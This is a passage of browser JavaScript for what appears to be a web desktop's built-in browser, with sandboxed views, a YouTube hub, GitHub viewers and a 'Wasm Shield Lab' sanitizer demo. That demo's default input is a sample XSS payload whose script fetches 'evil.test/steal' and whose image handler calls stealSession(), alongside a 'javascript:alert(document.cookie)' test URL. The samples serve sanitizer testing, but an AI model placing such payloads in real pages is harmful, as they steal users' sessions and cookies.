      page.appendChild(hero);

      const dials = [
        ['📖 Wikipedia (WebAssembly)', 'Live Interactive View', 'https://ja.wikipedia.org/wiki/WebAssembly', 'live'],
        ['▶ YouTube Player', 'Watch YouTube inside jot OS', 'https://www.youtube.com', 'shield'],
        ['🐙 GitHub: WebAssembly/spec', 'Native Repo, Files & README', 'https://github.com/WebAssembly/spec', 'shield'],
        ['📰 Hacker News Live', 'Zero-Script Top Stories', 'https://news.ycombinator.com', 'shield'],
        ['🗺 OpenStreetMap Live', 'Sandboxed Interactive Map', 'https://www.openstreetmap.org/export/embed.html?bbox=139.68%2C35.65%2C139.79%2C35.72&layer=mapnik', 'live'],
        ['🛡 Wasm Shield Lab', 'Live XSS & Script Neutralizer', 'jot://shield', 'shield'],
        ['📄 Local /home/demo.html', 'Preview Local VFS HTML', 'jot://vfs/home/Documents/demo.html', 'shield'],
      ];
      const grid = document.createElement('div');
      grid.className = 'br-dial';
      for (const [title, sub, u, m] of dials) {
        const card = document.createElement('button');
        card.type = 'button'; card.className = 'br-card';
        card.innerHTML = '<b></b><span></span>';
        card.querySelector('b').textContent = title;
        card.querySelector('span').textContent = sub;
        card.onclick = () => navigateBrowserTab(tab, u, true, m);
        grid.appendChild(card);
      }
      page.appendChild(grid);
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'shield_lab') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const defaultPayload =
        '<title>Untrusted Promo Page</title>\n' +
        '<h1>Special Offer</h1>\n' +
        '<script>alert("XSS attack!"); fetch("https://evil.test/steal");</script>\n' +
        '<iframe src="https://ads.doubleclick.net/track"></iframe>\n' +
        '<p>Hello &amp; welcome to <b>jot Browser</b>!</p>\n' +
        '<img src="x" onerror="stealSession()">\n' +
        '<ul><li>Scripts &amp; iframes stripped in Wasm</li><li>Zero heap allocation, formally verified</li></ul>';
      page.innerHTML =
        '<div class="hub-head"><div><b>🛡 Live Wasm Web Shield Lab (<code>jot_browser_shield.wasm</code>)</b><p class="dim xs-note">Paste any untrusted HTML or XSS payload below and run the 4-verified pure-Wasm sanitizer in real time.</p></div><div class="wasm-foot-btns"><button type="button" class="xs" id="br-lab-badurl">Test javascript: URL</button><button type="button" class="primary xs" id="br-lab-run">▶ Run Wasm Shield</button></div></div>' +
        '<textarea id="br-lab-in" class="br-lab-ta" spellcheck="false"></textarea>' +
        '<div id="br-lab-kpis" class="br-lab-kpis"></div>' +
        '<div id="br-lab-out" class="br-article"></div>';
      const ta = page.querySelector('#br-lab-in');
      ta.value = defaultPayload;
      const runLab = async () => {
        const sh = await ensureWebShield();
        const r = sh.sanitizeHtml(ta.value);
        const kpis = page.querySelector('#br-lab-kpis');
        const rows = [
          ['EXEC TIME', r.execUs + ' us'],
          ['SCRIPTS STRIPPED', String(r.scriptsStripped)],
          ['EMBEDS STRIPPED', String(r.embedsStripped)],
          ['HANDLERS / TRACKERS', String(r.handlersStripped)],
          ['TAGS PARSED', String(r.tagsSeen)],
          ['SIZE REDUCTION', r.bytesIn + ' → ' + r.bytesOut + ' B'],
        ];
        kpis.replaceChildren(...rows.map(([k, v]) => {
          const d = document.createElement('div');
          d.innerHTML = '<dt></dt><dd></dd>';
          d.querySelector('dt').textContent = k;
          d.querySelector('dd').textContent = v;
          return d;
        }));
        const out = page.querySelector('#br-lab-out');
        out.replaceChildren(renderSafeMarkdown((r.title ? '# ' + r.title + '\n\n' : '') + r.cleanText));
        tab.shieldStat = { blocked: false, text: '🛡 ' + r.scriptsStripped + ' scr / ' + r.embedsStripped + ' emb / ' + r.handlersStripped + ' hnd · ' + r.execUs + ' us' };
        renderBrowserChrome();
      };
      page.querySelector('#br-lab-run').onclick = runLab;
      page.querySelector('#br-lab-badurl').onclick = () => navigateBrowserTab(tab, 'javascript:alert(document.cookie)', true);
      view.replaceChildren(page);
      runLab();
      return;
    }

    if (c.kind === 'blocked') {
      const box = document.createElement('div');
      box.className = 'br-blocked';
      box.innerHTML = '<h2>🛑 Navigation Blocked by jot_browser_shield.wasm</h2><p></p><div class="dim xs-note"></div><div class="wasm-foot-btns"><button type="button" class="primary xs" id="br-blk-home">Return to Start Page</button></div>';
      box.querySelector('p').textContent = c.policy.reason;
      box.querySelector('.xs-note').textContent = 'Blocked URL: ' + c.url + ' · Verdict: ' + c.policy.kind + ' (' + c.policy.execUs + ' us · JOT-WASM-CERT/1)';
      box.querySelector('#br-blk-home').onclick = () => navigateBrowserTab(tab, 'jot://home', true);
      view.replaceChildren(box);
      return;
    }

    if (c.kind === 'live_iframe' || c.kind === 'local_live') {
      const bar = document.createElement('div');
      bar.className = 'br-live-bar';
      bar.innerHTML = '<span>🌐 Live Sandboxed View (URL verified by Wasm)</span><div class="wasm-foot-btns"><button type="button" class="xs" id="br-to-shield">🛡 Shield Reader</button><a class="os-btn-link xs" id="br-ext-a" target="_blank" rel="noopener noreferrer">↗ Open External</a></div>';
      bar.querySelector('#br-to-shield').onclick = () => navigateBrowserTab(tab, c.externalUrl || c.url, false, 'shield');
      const a = bar.querySelector('#br-ext-a');
      if (c.kind === 'live_iframe') a.href = c.externalUrl || c.url; else a.hidden = true;
      const ifr = document.createElement('iframe');
      ifr.className = 'br-iframe';
      ifr.setAttribute('sandbox', 'allow-scripts allow-same-origin allow-forms allow-popups allow-presentation');
      ifr.setAttribute('allow', 'accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; fullscreen');
      ifr.setAttribute('referrerpolicy', 'strict-origin-when-cross-origin');
      if (c.kind === 'local_live') ifr.srcdoc = c.rawHtml || '';
      else ifr.src = c.url;
      view.replaceChildren(bar, ifr);
      return;
    }

    if (c.kind === 'youtube_portal') {
      const page = document.createElement('div');
      page.className = 'br-page';

      // Top YouTube bar (search keywords OR paste any YouTube URL/ID + optional API key)
      const top = document.createElement('div');
      top.className = 'br-yt-box';
      top.innerHTML =
        '<div class="br-yt-bar">' +
          '<span class="br-yt-brand">▶ YouTube</span>' +
          '<form class="br-search-box" id="br-yt-form"><input id="br-yt-in" type="text" placeholder="動画を検索（例: synthwave, game engine）または YouTube URL / Video ID を貼り付け…"><button type="submit" class="primary xs">Search / Play</button></form>' +
          '<button type="button" class="ghost xs" id="br-yt-key-btn" title="Optional YouTube Data API v3 key for full search">🔑 API Key</button>' +
          '<a class="xs" href="https://www.youtube.com" target="_blank" rel="noopener noreferrer">↗ YouTube.com</a>' +
        '</div>' +
        '<div class="br-yt-keybox" id="br-yt-keybox" hidden>' +
          '<span class="dim xs-note">Optional YouTube Data API v3 key (sessionStorage only):</span>' +
          '<input id="br-yt-key-in" type="password" placeholder="AIza…">' +
          '<button type="button" class="primary xs" id="br-yt-key-save">Save</button>' +
          '<button type="button" class="ghost xs" id="br-yt-key-clr">Clear</button>' +
        '</div>' +
        '<div class="br-yt-tabs" id="br-yt-tabs"></div>';
      const ytIn = top.querySelector('#br-yt-in');
      ytIn.value = c.query || '';
      const keyBox = top.querySelector('#br-yt-keybox');
      top.querySelector('#br-yt-key-btn').onclick = () => { keyBox.hidden = !keyBox.hidden; };
      top.querySelector('#br-yt-key-save').onclick = () => {
        const k = top.querySelector('#br-yt-key-in').value.trim();
        try { if (k) sessionStorage.setItem('jot_os_yt_api_key', k); } catch {}
        keyBox.hidden = true;
        notify('Saved YouTube API key (session only)', 'ok');
      };
      top.querySelector('#br-yt-key-clr').onclick = () => {
        try { sessionStorage.removeItem('jot_os_yt_api_key'); } catch {}
        top.querySelector('#br-yt-key-in').value = '';
        keyBox.hidden = true;
        notify('Cleared YouTube API key', '');
      };
      const playVideoInHub = async (vid, fallbackTitle = '', fallbackAuthor = '', startSec = 0) => {
        const vObj = { id: vid, title: fallbackTitle || ('YouTube · ' + vid), author: fallbackAuthor || 'YouTube', startSec };
        c.activeVideo = vObj;
        tab.title = vObj.title;
        tab.url = 'https://www.youtube.com/watch?v=' + vid + (startSec > 0 ? ('&t=' + startSec + 's') : '');
        tab.shieldStat = { blocked: false, text: '▶ Playing ' + vid + ' · URL verified' };
        recordYtHistory(vObj);
        renderBrowserWindow();
        const meta = await resolveYouTubeMeta(vid);
        if (meta && c.activeVideo && c.activeVideo.id === vid) {
          c.activeVideo.title = meta.title;
          c.activeVideo.author = meta.author;
          tab.title = meta.title;
          recordYtHistory(c.activeVideo);
          const tEl = view.querySelector('#br-yt-now-title');
          const aEl = view.querySelector('#br-yt-now-author');
          if (tEl) tEl.textContent = meta.title;
          if (aEl) aEl.textContent = meta.author;
          renderBrowserChrome();
        }
      };

      top.querySelector('#br-yt-form').onsubmit = async ev => {
        ev.preventDefault();
        const raw = ytIn.value.trim();
        if (!raw) return;
        const directId = extractYouTubeId(raw) || (/^[a-zA-Z0-9_-]{11}$/.test(raw) ? raw : '');
        if (directId) {
          playVideoInHub(directId, '', '', extractYouTubeStartSec(raw));
          return;
        }
        c.query = raw;
        c.activeCat = '';
        tab.loading = true;
        renderBrowserChrome();
        c.videos = await searchYouTubeVideos(raw);
        tab.loading = false;
        tab.title = 'YouTube: ' + raw;
        tab.shieldStat = { blocked: false, text: '▶ YouTube · ' + c.videos.length + ' videos · 0 scripts' };
        renderBrowserWindow();
      };

      const tabsEl = top.querySelector('#br-yt-tabs');
      tabsEl.replaceChildren(...YT_CATEGORIES.map(cat => {
        const b = document.createElement('button');
        b.type = 'button';
        b.className = 'br-yt-tab' + (c.activeCat === cat.id ? ' on' : '');
        b.textContent = cat.label;
        b.onclick = async () => {
          c.activeCat = cat.id;
          c.query = '';
          if (cat.id === 'history') { c.videos = ytHistory.slice(); renderBrowserWindow(); return; }
          if (cat.id === 'saved') { c.videos = ytSaved.slice(); renderBrowserWindow(); return; }
          tab.loading = true; renderBrowserChrome();
          c.videos = await searchYouTubeVideos(cat.q);
          tab.loading = false;
          tab.shieldStat = { blocked: false, text: '▶ YouTube · ' + cat.label + ' (' + c.videos.length + ')' };
          renderBrowserWindow();
        };
        return b;
      }));
      page.appendChild(top);

      // Active Inline Widescreen Player Stage
      if (c.activeVideo && c.activeVideo.id) {
        const v = c.activeVideo;
        const stage = document.createElement('div');
        stage.className = 'br-yt-stage';
        const ifr = document.createElement('iframe');
        ifr.className = 'br-yt-player';
        ifr.src = 'https://www.youtube-nocookie.com/embed/' + encodeURIComponent(v.id) + '?rel=0' + (v.startSec > 0 ? ('&start=' + v.startSec) : '');
        ifr.setAttribute('sandbox', 'allow-scripts allow-same-origin allow-forms allow-popups allow-presentation');
        ifr.setAttribute('allow', 'accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; fullscreen');
        ifr.setAttribute('allowfullscreen', '');
        ifr.setAttribute('referrerpolicy', 'strict-origin-when-cross-origin');
        const metaBar = document.createElement('div');
        metaBar.className = 'br-yt-meta';
        const isSaved = ytSaved.some(s => s.id === v.id);
        metaBar.innerHTML =
          '<div><b id="br-yt-now-title"></b><div class="dim xs-note" id="br-yt-now-author"></div></div>' +
          '<div class="wasm-foot-btns">' +
            '<button type="button" class="xs" id="br-yt-save-btn"></button>' +
            '<a class="xs" target="_blank" rel="noopener noreferrer" id="br-yt-watch-ext">↗ Watch on YouTube</a>' +
          '</div>';
        metaBar.querySelector('#br-yt-now-title').textContent = v.title;
        metaBar.querySelector('#br-yt-now-author').textContent = v.author || 'YouTube';
        metaBar.querySelector('#br-yt-watch-ext').href = 'https://www.youtube.com/watch?v=' + encodeURIComponent(v.id);
        const sb = metaBar.querySelector('#br-yt-save-btn');
        sb.textContent = isSaved ? '★ Saved' : '☆ Save';
        sb.onclick = () => {
          const idx = ytSaved.findIndex(s => s.id === v.id);
          if (idx >= 0) { ytSaved.splice(idx, 1); notify('Removed from Saved Videos', ''); }
          else { ytSaved.unshift({ id: v.id, title: v.title, author: v.author || 'YouTube' }); notify('★ Saved video to Vault', 'ok'); }
          if (lastVaultInfo.verified) saveVault(true).catch(() => {});
          renderBrowserWindow();
        };
        stage.append(ifr, metaBar);
        page.appendChild(stage);
      }

      // 16:9 Thumbnail Grid
      const grid = document.createElement('div');
      grid.className = 'br-yt-grid';
      const vids = Array.isArray(c.videos) ? c.videos : [];
      for (const v of vids) {
        const card = document.createElement('button');
        card.type = 'button';
        card.className = 'br-yt-card' + (c.activeVideo && c.activeVideo.id === v.id ? ' playing' : '');
        card.innerHTML =
          '<div class="br-yt-thumb-wrap"><img class="br-yt-thumb" loading="lazy" alt=""><span class="br-yt-play-badge">▶ Play</span></div>' +
          '<div class="br-yt-info"><div class="br-yt-title"></div><div class="br-yt-sub"></div></div>';
        const img = card.querySelector('.br-yt-thumb');
        img.src = 'https://i.ytimg.com/vi/' + encodeURIComponent(v.id) + '/hqdefault.jpg';
        img.alt = v.title || '';
        card.querySelector('.br-yt-title').textContent = v.title || ('YouTube · ' + v.id);
        card.querySelector('.br-yt-sub').textContent = v.author || 'YouTube';
        card.onclick = () => playVideoInHub(v.id, v.title, v.author, 0);
        grid.appendChild(card);
      }
      if (!vids.length) {
        const empty = document.createElement('p');
        empty.className = 'dim xs-note';
        empty.textContent = c.activeCat === 'history' ? 'No watch history yet — click any video or paste a YouTube URL above.'
          : c.activeCat === 'saved' ? 'No saved videos yet — click "☆ Save" while watching a video.'
          : 'No videos found for this query. Try another keyword, paste a YouTube URL, or add an optional YouTube API key.';
        page.appendChild(empty);
      } else {
        page.appendChild(grid);
      }
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'github_repo') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const hd = document.createElement('div');
      hd.className = 'br-gh-head';
      const m = c.meta || {};
      hd.innerHTML =
        '<div class="br-gh-title"><b>🐙 ' + c.owner + '/' + c.repo + (c.subPath ? (' / ' + c.subPath) : '') + '</b><div class="wasm-foot-btns">' +
          (c.subPath ? '<button type="button" class="xs" id="br-gh-up">↑ Up</button>' : '') +
          '<a class="xs" target="_blank" rel="noopener noreferrer" id="br-gh-ext">↗ Open on GitHub</a>' +
        '</div></div>' +
        '<div class="dim xs-note"></div>' +
        '<div class="br-gh-stats"></div>';
      hd.querySelector('#br-gh-ext').href = c.url;
      if (c.subPath && hd.querySelector('#br-gh-up')) {
        const upPath = c.subPath.split('/').slice(0, -1).join('/');
        hd.querySelector('#br-gh-up').onclick = () => navigateBrowserTab(tab, upPath ? ('https://github.com/' + c.owner + '/' + c.repo + '/tree/' + c.branch + '/' + upPath) : ('https://github.com/' + c.owner + '/' + c.repo), true, 'shield');
      }
      hd.querySelector('.xs-note').textContent = m.description || (c.meta ? 'Repository files & README via GitHub API (zero scripts)' : 'Private repository or API rate-limited — click "↗ Open on GitHub" to view signed in.');
      hd.querySelector('.br-gh-stats').textContent = c.meta
        ? ('★ ' + (m.stargazers_count || 0) + ' stars · ⑂ ' + (m.forks_count || 0) + ' forks · ' + (m.language || 'Code') + ' · branch: ' + c.branch)
        : 'Public GitHub API returned 404/403 (private repo or unauthenticated limit)';
      page.appendChild(hd);

      if (c.entries && c.entries.length) {
        const tree = document.createElement('div');
        tree.className = 'br-gh-tree';
        for (const e of c.entries.slice(0, 60)) {
          const row = document.createElement('button');
          row.type = 'button'; row.className = 'br-gh-row';
          const left = document.createElement('span');
          left.textContent = (e.type === 'dir' ? '📁 ' : '📄 ') + e.name;
          const right = document.createElement('span');
          right.className = 'dim';
          right.textContent = e.type === 'dir' ? 'dir' : ((e.size || 0) + ' B');
          row.append(left, right);
          row.onclick = () => {
            const kindSeg = e.type === 'dir' ? 'tree' : 'blob';
            navigateBrowserTab(tab, 'https://github.com/' + c.owner + '/' + c.repo + '/' + kindSeg + '/' + c.branch + '/' + e.path, true, 'shield');
          };
          tree.appendChild(row);
        }
        page.appendChild(tree);
      }
      if (c.readme) {
        const art = document.createElement('article');
        art.className = 'br-article';
        art.replaceChildren(renderSafeMarkdown(c.readme, {
          baseRawUrl: 'https://raw.githubusercontent.com/' + c.owner + '/' + c.repo + '/' + c.branch + '/',
          baseLinkUrl: 'https://github.com/' + c.owner + '/' + c.repo + '/blob/' + c.branch + '/',
          onLink: href => navigateBrowserTab(tab, href, true),
        }));
        page.appendChild(art);
      }
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'github_file') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const strip = document.createElement('div');
      strip.className = 'br-meta-strip';
      strip.innerHTML = '<span></span><div class="wasm-foot-btns"><button type="button" class="xs" id="br-gh-back">← Repo Root</button><a class="xs" id="br-gh-fext" target="_blank" rel="noopener noreferrer">↗ GitHub</a></div>';
      strip.querySelector('span').textContent = '🐙 ' + c.owner + '/' + c.repo + ' · ' + c.path + ' (' + c.code.length + ' B)';
      strip.querySelector('#br-gh-back').onclick = () => navigateBrowserTab(tab, 'https://github.com/' + c.owner + '/' + c.repo, true, 'shield');
      strip.querySelector('#br-gh-fext').href = c.url;
      const pre = document.createElement('pre');
      pre.className = 'br-gh-code';
      pre.textContent = c.code;
      page.append(strip, pre);
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'search' || c.kind === 'feed') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const head = document.createElement('div');
      head.className = 'br-meta-strip';
      if (c.kind === 'search') {
        head.innerHTML = '<span></span><div class="br-search-ext"><a class="xs" id="br-ext-yt" target="_blank" rel="noopener noreferrer">▶ YouTube ↗</a><a class="xs" id="br-ext-gg" target="_blank" rel="noopener noreferrer">🔍 Google ↗</a><a class="xs" id="br-ext-ddg" target="_blank" rel="noopener noreferrer">🦆 DuckDuckGo ↗</a></div>';
        head.querySelector('span').textContent = '🔍 "' + c.query + '" · ' + c.items.length + ' results · 0 scripts';
        head.querySelector('#br-ext-yt').href = 'https://www.youtube.com/results?search_query=' + encodeURIComponent(c.query);
        head.querySelector('#br-ext-gg').href = 'https://www.google.com/search?q=' + encodeURIComponent(c.query);
        head.querySelector('#br-ext-ddg').href = 'https://duckduckgo.com/?q=' + encodeURIComponent(c.query);
      } else {
        head.textContent = '📰 ' + c.heading + ' · ' + c.items.length + ' items · 0 scripts';
      }
      page.appendChild(head);
      const list = document.createElement('div');
      list.className = 'br-link-list';
      for (const item of c.items) {
        const row = document.createElement('button');
        row.type = 'button'; row.className = 'br-sr-card';
        row.innerHTML = '<div class="br-sr-top"><span class="br-badge"></span><span class="br-sr-dom"></span><span class="br-sr-score"></span></div><div class="br-sr-title"></div><div class="br-sr-snip"></div>';
        const bd = row.querySelector('.br-badge');
        if (item.badge) bd.classList.add(item.badge);
        bd.textContent = item.tag || 'WEB';
        row.querySelector('.br-sr-dom').textContent = item.domain || item.url;
        if (typeof item.score === 'number') row.querySelector('.br-sr-score').textContent = 'BM25 ' + item.score.toFixed(1);
        row.querySelector('.br-sr-title').textContent = item.title;
        if (c.kind === 'search') renderHighlightedSnippet(row.querySelector('.br-sr-snip'), item.desc || '', c.query);
        else row.querySelector('.br-sr-snip').textContent = item.desc || '';
        row.onclick = () => {
          if (item.extOnly) { window.open(item.url, '_blank', 'noopener,noreferrer'); return; }
          navigateBrowserTab(tab, item.url, true, item.mode || '');
        };
        list.appendChild(row);
      }
      if (!c.items.length) {
        const p = document.createElement('p'); p.className = 'dim'; p.textContent = 'No instant results found. Use the Google / YouTube buttons above.';
        list.appendChild(p);
      }
      page.appendChild(list);
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'reader') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const st = c.stats || {};
      const strip = document.createElement('div');
      strip.className = 'br-meta-strip';
      strip.innerHTML = '<span></span><div class="wasm-foot-btns"><button type="button" class="xs" id="br-rd-live">🌐 Try Live View</button><a class="xs" id="br-rd-ext" target="_blank" rel="noopener noreferrer">↗ Host Tab</a></div>';
      strip.querySelector('span').textContent = '🛡 Wasm Shield Verified · ' + (st.scriptsStripped || 0) + ' scripts · ' + (st.embedsStripped || 0) + ' embeds · ' + (st.handlersStripped || 0) + ' handlers stripped · ' + (st.execUs || 1) + ' us';
      strip.querySelector('#br-rd-live').onclick = () => navigateBrowserTab(tab, c.url, false, 'live');
      const ea = strip.querySelector('#br-rd-ext');
      if (/^https?:/i.test(c.url)) ea.href = c.url; else ea.hidden = true;
      const art = document.createElement('article');
      art.className = 'br-article';
      art.replaceChildren(renderSafeMarkdown((c.title ? '# ' + c.title + '\n\n' : '') + (c.text || '(empty)'), {
        baseLinkUrl: /^https?:/i.test(c.url) ? c.url : '',
        onLink: href => navigateBrowserTab(tab, href, true),
      }));
      page.append(strip, art);
      view.replaceChildren(page);
      return;
    }

    const page = document.createElement('div');
    page.className = 'br-page';
    const box = document.createElement('div');
    box.className = 'hub-box';
    box.innerHTML = '<h3></h3><p class="dim xs-note"></p><div class="wasm-foot-btns"><button type="button" class="primary xs" id="br-fb-live">🌐 Open in Sandboxed Live Frame</button><a class="xs" id="br-fb-ext" target="_blank" rel="noopener noreferrer">↗ Open in Host Browser Tab</a><button type="button" class="ghost xs" id="br-fb-home">⌂ Start Page</button></div>';
    box.querySelector('h3').textContent = c.kind === 'cors_fallback' ? 'Cross-Origin Fetch Restricted by Target Server' : (c.title || 'Page Load Notice');
    box.querySelector('p').textContent = c.kind === 'cors_fallback'
      ? ('Target site (' + c.url + ') blocks direct static-browser CORS reading (' + c.reason + '). You can still open it in Sandboxed Live Frame or a new host tab.')
      : (c.message || 'Unable to load page.');
    const liveB = box.querySelector('#br-fb-live');
    if (c.kind === 'cors_fallback') liveB.onclick = () => navigateBrowserTab(tab, c.url, false, 'live');
    else liveB.hidden = true;
    const extA = box.querySelector('#br-fb-ext');
    const extUrl = c.url || c.fallbackUrl || '';
    if (/^https?:/i.test(extUrl)) extA.href = extUrl; else extA.hidden = true;
    box.querySelector('#br-fb-home').onclick = () => navigateBrowserTab(tab, 'jot://home', true);
    page.appendChild(box);
    view.replaceChildren(page);
  }

  function openBrowserWindow(initialUrl = 'jot://home') {
    const win = createOrFocusWindow({ id: 'browser', appId: 'browser', kind: 'native', title: 'jot Browser · Wasm Shield', icon: '🌐', w: 920, h: 610, x: 110, y: 20 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="br-shell">' +
          '<div id="br-tabbar" class="br-tabbar"></div>' +
          '<div class="br-nav">' +
            '<button type="button" class="br-nav-btn" id="br-back" title="Back">←</button>' +
            '<button type="button" class="br-nav-btn" id="br-fwd" title="Forward">→</button>' +
            '<button type="button" class="br-nav-btn" id="br-reload" title="Reload">↻</button>' +
            '<button type="button" class="br-nav-btn" id="br-home" title="Start Page">⌂</button>' +
            '<form id="br-addr-form" class="br-addr-form"><input id="br-url" class="br-addr" type="text" autocomplete="off" spellcheck="false" placeholder="https://… , jot://home , or search…"></form>' +
            '<button type="button" class="br-nav-btn" id="br-bm-add" title="Toggle Bookmark">★</button>' +
            '<button type="button" class="br-nav-btn on" id="br-mode-shield" title="Fast Wasm-Shielded Reader">🛡 Shield</button>' +
            '<button type="button" class="br-nav-btn" id="br-mode-live" title="Sandboxed Live Frame">🌐 Live</button>' +
            '<button type="button" class="br-shield-pill" id="br-shield-pill" title="Open Wasm Shield Lab">🛡 Verified</button>' +
          '</div>' +
          '<div id="br-bmarks" class="br-bmarks"></div>' +
          '<div id="br-view" class="br-view"></div>' +
        '</div>';

      win.bodyEl.querySelector('#br-addr-form').onsubmit = ev => {
        ev.preventDefault();
        const t = activeBrowserTab() || createBrowserTab('jot://home');
        navigateBrowserTab(t, $('br-url').value, true);
      };
      win.bodyEl.querySelector('#br-back').onclick = () => {
        const t = activeBrowserTab();
        if (t && t.histIdx > 0) { t.histIdx--; navigateBrowserTab(t, t.history[t.histIdx], false); }
      };
      win.bodyEl.querySelector('#br-fwd').onclick = () => {
        const t = activeBrowserTab();
        if (t && t.histIdx < t.history.length - 1) { t.histIdx++; navigateBrowserTab(t, t.history[t.histIdx], false); }
      };
      win.bodyEl.querySelector('#br-reload').onclick = () => {
        const t = activeBrowserTab();
        if (t) navigateBrowserTab(t, t.url, false);
      };
      win.bodyEl.querySelector('#br-home').onclick = () => {
        const t = activeBrowserTab() || createBrowserTab('jot://home');
        navigateBrowserTab(t, 'jot://home', true);
      };
      win.bodyEl.querySelector('#br-mode-shield').onclick = () => {
        const t = activeBrowserTab();
        if (t) navigateBrowserTab(t, t.url, false, 'shield');
      };
      win.bodyEl.querySelector('#br-mode-live').onclick = () => {
        const t = activeBrowserTab();
        if (t) navigateBrowserTab(t, t.url, false, 'live');
      };
      win.bodyEl.querySelector('#br-shield-pill').onclick = () => {
        const t = activeBrowserTab() || createBrowserTab('jot://shield');
        navigateBrowserTab(t, 'jot://shield', true);
      };
      win.bodyEl.querySelector('#br-bm-add').onclick = () => {
        const t = activeBrowserTab();
        if (!t) return;
        const idx = browserBookmarks.findIndex(b => b.url === t.url);
        if (idx >= 0) { browserBookmarks.splice(idx, 1); notify('Removed bookmark', ''); }
        else { browserBookmarks.push({ title: (t.title || t.url).slice(0, 22), url: t.url, mode: t.mode }); notify('★ Bookmarked ' + t.title, 'ok'); }
        renderBrowserChrome();
        if (lastVaultInfo.verified) saveVault(true).catch(() => {});
      };
    }
    if (!browserTabs.length) {
      const t = createBrowserTab(initialUrl);
      navigateBrowserTab(t, initialUrl, true);
    } else if (initialUrl && initialUrl !== 'jot://home') {
      const t = createBrowserTab(initialUrl);
      navigateBrowserTab(t, initialUrl, true);
    } else {
      renderBrowserWindow();
    }
    return win;
  }

  // ---- Command Rail, Bottom Status Strip, Volume Popover & Quick Command Palette -------------------------------
  function allDesktopItems() {
    const items = [
      ...NATIVE_APPS.map(a => ({ id: a.id, label: a.label, icon: a.icon, desc: a.desc })),
      ...WASM_BUILTIN.map(a => ({ id: a.id, label: a.label, icon: a.icon, desc: a.desc })),
    ];
    for (const a of appLibrary.values()) {
      if (!a.builtin) items.push({ id: a.id, label: a.label, icon: a.icon || '✦', desc: 'Verified custom app' });
    }
    return items;
  }

  function railItems() {
    const items = [...NATIVE_APPS.map(a => ({ id: a.id, label: a.label, icon: a.icon, desc: a.desc }))];
    for (const b of WASM_BUILTIN) {
      if (installedPkgIds.has(b.id)) items.push({ id: b.id, label: b.label, icon: b.icon, desc: b.desc });
    }
    for (const a of appLibrary.values()) {
      if (!a.builtin) items.push({ id: a.id, label: a.label, icon: a.icon || '✦', desc: 'Verified custom app' });
    }
    return items;
  }

  function renderRail() {
    const el = $('os-rail');
    if (!el) return;
    const runningIds = new Set(Array.from(windows.values()).map(w => w.appId));
    el.replaceChildren(...railItems().map(item => {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'rail-btn' + (runningIds.has(item.id) ? ' running' : '') + (recentlyInstalledId === item.id ? ' just-installed' : '');
      b.title = item.label + ' — ' + item.desc;
      b.innerHTML = '<span class="rail-glyph">' + item.icon + '</span><span class="rail-lbl"></span>';
      b.querySelector('.rail-lbl').textContent = item.label.split(' ')[0];
      b.onclick = () => openApp(item.id);
      return b;
    }));
  }

  function renderTaskStrip() {
    const el = $('os-task-chips');
    if (!el) return;
    el.replaceChildren(...Array.from(windows.values()).map(w => {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'task-chip' + (w.id === focusedWinId && !w.minimized ? ' on' : '') + (w.minimized ? ' min' : '');
      b.textContent = w.icon + ' ' + w.title;
      b.onclick = () => {
        if (w.minimized) { w.minimized = false; w.el.hidden = false; focusWindow(w.id); }
        else if (w.id === focusedWinId) minimizeWindow(w.id);
        else focusWindow(w.id);
      };
      b.oncontextmenu = ev => {
        ev.preventDefault(); ev.stopPropagation();
        showContextMenu(ev.clientX, ev.clientY, [
          { icon: '◧', label: 'Snap Left', action: () => snapWindow(w.id, 'left') },
          { icon: '◨', label: 'Snap Right', action: () => snapWindow(w.id, 'right') },
          { icon: '×', label: 'Close', danger: true, action: () => closeWindow(w.id) },
        ]);
      };
      return b;
    }));
  }

  function renderVolumeUi() {
    if (!sys()) return;
    const a = sys().getAudioState();
    const btn = $('os-bar-sound');
    if (btn) {
      btn.textContent = a.muted ? '🔇 Muted' : '🔊 ' + a.volume + '%';
      btn.classList.toggle('active-pill', !a.muted);
    }
    if ($('vol-range')) $('vol-range').value = String(a.volume);
    if ($('vol-pct')) $('vol-pct').textContent = a.muted ? 'Muted' : a.volume + '%';
    if ($('vol-mute-btn')) $('vol-mute-btn').textContent = a.muted ? 'Unmute' : 'Mute';
    if ($('vol-vu-fill')) $('vol-vu-fill').style.width = a.peak + '%';
    const sinkSel = $('vol-sink');
    if (sinkSel && Array.isArray(a.outputs) && a.outputs.length && sinkSel.options.length !== a.outputs.length) {
      sinkSel.replaceChildren(...a.outputs.map(o => Object.assign(document.createElement('option'), { value: o.deviceId, textContent: o.label })));
      sinkSel.value = a.sinkId || '';
      sinkSel.disabled = !a.sinkSupported;
    }
  }

  function renderStatusBarPills() {
    if ($('os-bar-vault')) {
      $('os-bar-vault').textContent = lastVaultInfo.verified ? '🔒 ' + lastVaultInfo.sha256.slice(0, 8) : '🔒 Save';
      $('os-bar-vault').classList.toggle('active-pill', lastVaultInfo.verified);
    }
    const aiPill = $('os-bar-ai');
    if (aiPill) {
      const avail = lastAiScan.discovered.filter(d => d.available && d.provider !== 'browser').length;
      aiPill.textContent = activeAiChoice.model ? '✦ ' + activeAiChoice.model.replace(/^cli:/, '') : (avail ? '✦ ' + avail + ' AI' : '✦ AI Hub');
      aiPill.classList.toggle('active-pill', !!activeAiChoice.model);
    }
  }

  function toggleSpotlight(force) {
    const ov = $('os-spotlight');
    if (!ov) return;
    const show = typeof force === 'boolean' ? force : ov.hidden;
    ov.hidden = !show;
    if (show) { const inp = $('os-spot-in'); inp.value = ''; renderSpotlight(''); setTimeout(() => inp.focus(), 10); }
  }

  function renderSpotlight(q) {
    const list = $('os-spot-list');
    if (!list) return;
    const query = String(q || '').trim().toLowerCase();
